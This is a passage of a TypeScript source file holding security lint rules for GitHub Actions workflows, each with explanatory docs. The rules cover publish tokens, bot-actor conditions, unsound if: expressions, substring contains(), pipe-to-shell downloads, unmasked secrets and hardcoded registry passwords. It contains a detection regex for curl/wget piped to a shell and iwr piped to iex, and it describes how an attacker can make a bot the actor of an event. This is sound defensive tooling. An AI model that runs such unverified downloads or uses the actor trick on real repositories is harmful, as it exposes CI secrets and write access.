Configure the repository and workflow as a trusted publisher on the registry, then:

    permissions:
      id-token: write
    # …and drop the token from env: / password:`,
  check(m, report) {
    for (const job of m.jobs) {
      for (const step of job.steps) {
        const uses = text(step.uses)?.toLowerCase() ?? "";
        if (uses.startsWith("pypa/gh-action-pypi-publish@")) {
          const password = scalarAt(step.with, "password");
          if (password && /secrets\./.test(text(password) ?? "")) {
            report({ ...at(password), message: "Publishes to PyPI with a long-lived API token" });
          }
          continue;
        }
        if (uses.startsWith("js-devtools/npm-publish@")) {
          const token = scalarAt(step.with, "token");
          if (token) report({ ...at(token), message: "Publishes to npm with a long-lived token" });
          continue;
        }
        const run = text(step.run) ?? "";
        for (const t of TOKEN_PUBLISH) {
          if (!step.run || !t.run.test(run)) continue;
          const token = t.env.find((name) => /secrets\./.test(envText(m, job, step, name) ?? ""));
          if (token) {
            report({
              ...at(step.run),
              message: `Publishes to ${t.registry} with a long-lived token (${token})`,
            });
          }
        }
      }
    }
  },
};

// ---------------------------------------------------------------------------

/** Every job- and step-level `if:` in the file. */
function conditions(m: Model): YScalar[] {
  const out: YScalar[] = [];
  for (const job of m.jobs) {
    const own = job.node === m.root ? undefined : scalarAt(job.node, "if");
    if (own) out.push(own);
    for (const step of job.steps) {
      const cond = scalarAt(step.node, "if");
      if (cond) out.push(cond);
    }
  }
  return out;
}

const PRIVILEGED = ["pull_request_target", "workflow_run", "issue_comment"];

/** `github.actor == 'x[bot]'` or the reverse, also via contains/startsWith, and the bot ids. */
const BOT_CHECK =
  /github\.(?:triggering_)?actor(?:_id)?\s*==\s*['"][^'"]*\[bot\]['"]|['"][^'"]*\[bot\]['"]\s*==\s*github\.(?:triggering_)?actor|(?:contains|startswith|endswith)\(\s*github\.(?:triggering_)?actor\s*,\s*['"][^'"]*\[bot\]|github\.actor_id\s*==\s*['"]?(?:49699333|41898282|29139614)\b/gi;

const botConditions: Rule = {
  id: "bot-conditions",
  severity: "high",
  summary: "Trusts github.actor to be a bot in a privileged workflow",
  docs: `\`github.actor\` is whoever caused the latest event, not who wrote the code. In
pull_request_target, workflow_run and issue_comment workflows an attacker can make a bot the actor
(for example by asking Dependabot to rebase their PR), so a condition like

    if: github.actor == 'dependabot[bot]'

grants the attacker the bot's trust: auto-merge, secrets, a write token. Check who opened the PR
instead, and the PR's head repository:

    if: github.event.pull_request.user.login == 'dependabot[bot]'`,
  check(m, report) {
    if (!PRIVILEGED.some((t) => m.triggers.has(t))) return;
    for (const cond of conditions(m)) {
      const value = text(cond) ?? "";
      // A negated check (`!endsWith(github.actor, '[bot]')`) excludes bots and grants nothing.
      const trusted = [...value.matchAll(BOT_CHECK)].some(
        (hit) => !/!\s*$/.test(value.slice(0, hit.index)),
      );
      if (!trusted) continue;
      report({
        ...at(cond),
        message:
          "Trusts github.actor to be a bot; an attacker can make a bot the actor of their event",
        help: "Compare github.event.pull_request.user.login (who opened the PR) instead of github.actor.",
      });
    }
  },
};

// ---------------------------------------------------------------------------

const unsoundCondition: Rule = {
  id: "unsound-condition",
  severity: "high",
  summary: "`if:` with text around `${{ }}` is always true",
  docs: `GitHub evaluates \`if:\` as an expression only when the whole value is one \`\${{ … }}\` (or a
bare expression). Anything else, such as two expressions joined in text or a block scalar like

    if: |
      \${{ github.event_name == 'push' }}

is a string, and a non-empty string is always true: the step always runs, whatever guard it was
meant to have. Write the condition as one expression:

    if: github.event_name == 'push'`,
  check(m, report) {
    for (const cond of conditions(m)) {
      const value = text(cond) ?? "";
      if (!value.includes("${{")) continue;
      const spans = findSpans(value, 0, value.length);
      const whole = spans.length === 1 && spans[0]?.start === 0 && spans[0].end === value.length;
      if (whole) continue;
      report({
        ...at(cond),
        message:
          cond.type === "BLOCK_LITERAL" || cond.type === "BLOCK_FOLDED"
            ? "Block-scalar `if:` keeps a trailing newline, so it is a string and always true"
            : "`if:` mixes `${{ }}` with other text, so it is a string and always true",
        help: "Write it as a single expression without ${{ }} wrapping text, e.g. `if: a && b`.",
      });
    }
  },
};

// ---------------------------------------------------------------------------

/** contains('a b c', github.x): substring match on a string, not membership in a list. */
const UNSOUND_CONTAINS =
  /contains\(\s*'([^']*)'\s*,\s*((?:github|env|inputs|vars|steps|needs)\.[\w.*-]+)\s*\)/gi;

const unsoundContains: Rule = {
  id: "unsound-contains",
  severity: "medium",
  summary: "contains('string', value) matches substrings, not list items",
  docs: `\`contains('refs/heads/main refs/heads/release', github.ref)\` is a substring test on a string: it
is also true for a branch named \`refs/heads/mai\` or \`main\`. Anyone who can create a branch or
choose an input can satisfy it. Test membership in an array instead:

    if: contains(fromJSON('["refs/heads/main", "refs/heads/release"]'), github.ref)`,
  check(m, report) {
    for (const cond of conditions(m)) {
      for (const hit of (text(cond) ?? "").matchAll(UNSOUND_CONTAINS)) {
        report({
          ...at(cond),
          message: `contains('${hit[1] ?? ""}', ${hit[2] ?? ""}) is a substring test, so partial values match`,
          help: `Use contains(fromJSON('[...]'), ${hit[2] ?? "value"}) to test membership in a list.`,
        });
      }
    }
  },
};

// ---------------------------------------------------------------------------

/** curl … | sh, bash <(curl …), iwr … | iex. */
const PIPE_TO_SHELL =
  /\b(?:curl|wget)\b[^\n|;]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:ba|z|da)?sh\b|\b(?:ba|z)?sh\s+<\(\s*(?:curl|wget)\b|\b(?:iwr|irm|invoke-webrequest|invoke-restmethod)\b[^\n|;]*\|\s*iex\b/i;

const unverifiedDownload: Rule = {
  id: "unverified-download",
  severity: "low",
  summary: "Pipes a download straight into a shell (--strict)",
  docs: `\`curl https://… | sh\` runs whatever the server returns at that moment, with the job's token and
secrets, and leaves nothing to review or pin. Download to a file, check it against a pinned
checksum, then run it, or use a pinned action or package instead:

    curl -fsSLo install.sh https://example.com/install.sh
    echo "<sha256>  install.sh" | sha256sum -c -
    sh install.sh

Reported only with --strict: many official installers are distributed this way.`,
  check(m, report, strict) {
    if (!strict) return;
    for (const job of m.jobs) {
      for (const step of job.steps) {
        if (!step.run) continue;
        const [from, to] = span(step.run);
        const hit = PIPE_TO_SHELL.exec(m.text.slice(from, to));
        if (!hit) continue;
        report({
          start: from + hit.index,
          end: from + hit.index + hit[0].length,
          message: "Pipes a download straight into a shell without checking it",
        });
      }
    }
  },
};

// ---------------------------------------------------------------------------

const unredactedSecrets: Rule = {
  id: "unredacted-secrets",
  severity: "medium",
  summary: "fromJSON(secrets.X): fields of a structured secret are not masked",
  docs: `GitHub masks a secret's exact value in logs. Fields pulled out of a JSON secret with
\`fromJSON(secrets.X).field\` are new strings that were never registered as secrets, so they
print in clear text. Store each value you need as its own secret.`,
  check(m, report) {
    for (const s of fileExpressions(m)) {
      if (s.parsed?.calls.some((c) => c.startsWith("fromjson(secrets."))) {
        report({
          start: s.start,
          end: s.end,
          message: "fromJSON on a secret: the fields it yields are not masked in logs",
        });
      }
    }
  },
};

// ---------------------------------------------------------------------------

const hardcodedContainerCredentials: Rule = {
  id: "hardcoded-container-credentials",
  severity: "high",
  summary: "Registry password written into the workflow",
  docs: `A literal \`password:\` under \`container.credentials\` or \`services.*.credentials\` is a registry
credential in plain text in the repository, readable by anyone who can read the code. Use a
secret:

    credentials:
      username: \${{ github.actor }}
      password: \${{ secrets.REGISTRY_TOKEN }}`,
  check(m, report) {
    for (const job of m.jobs) {
      const containers = [mapAt(job.node, "container")];
      for (const svc of mapAt(job.node, "services")?.items ?? []) {
        if (isMap(svc.value)) containers.push(svc.value);
      }
      for (const c of containers) {
        const password = scalarAt(mapAt(c, "credentials"), "password");
        const value = text(password) ?? "";
        if (password && value !== "" && !value.includes("${{")) {
          report({
            ...at(password),
            message: "Container registry password is hardcoded in the workflow",
          });
        }
      }
    }
  },
};

export const rules: readonly Rule[] = [
  templateInjection,
  dangerousTriggers,
  githubEnv,
  overprovisionedSecrets,
  unpinnedUses,
  excessivePermissions,
  artipacked,
  secretsInherit,
  insecureCommands,
  cachePoisoning,
  unpinnedImages,
  useTrustedPublishing,
  botConditions,
  unsoundCondition,
  unsoundContains,
  unverifiedDownload,
  unredactedSecrets,
  hardcodedContainerCredentials,
];

/** Not a Rule object: reported from GitHub's own schema parser in audit(). */
export const schemaRule = {
  id: "schema",
  severity: "high" as Severity,
  summary: "File does not match GitHub's workflow or action schema",
  docs: `Reported by @actions/workflow-parser, the parser behind GitHub's own Actions editor support.
GitHub refuses to run a workflow with these errors. Unknown keys are reported only with --strict,
because GitHub ships new syntax before its published parser learns it.`,
};

export function findRule(
  id: string,
): Pick<Rule, "id" | "severity" | "summary" | "docs"> | undefined {
  return id === schemaRule.id ? schemaRule : rules.find((r) => r.id === id);
}
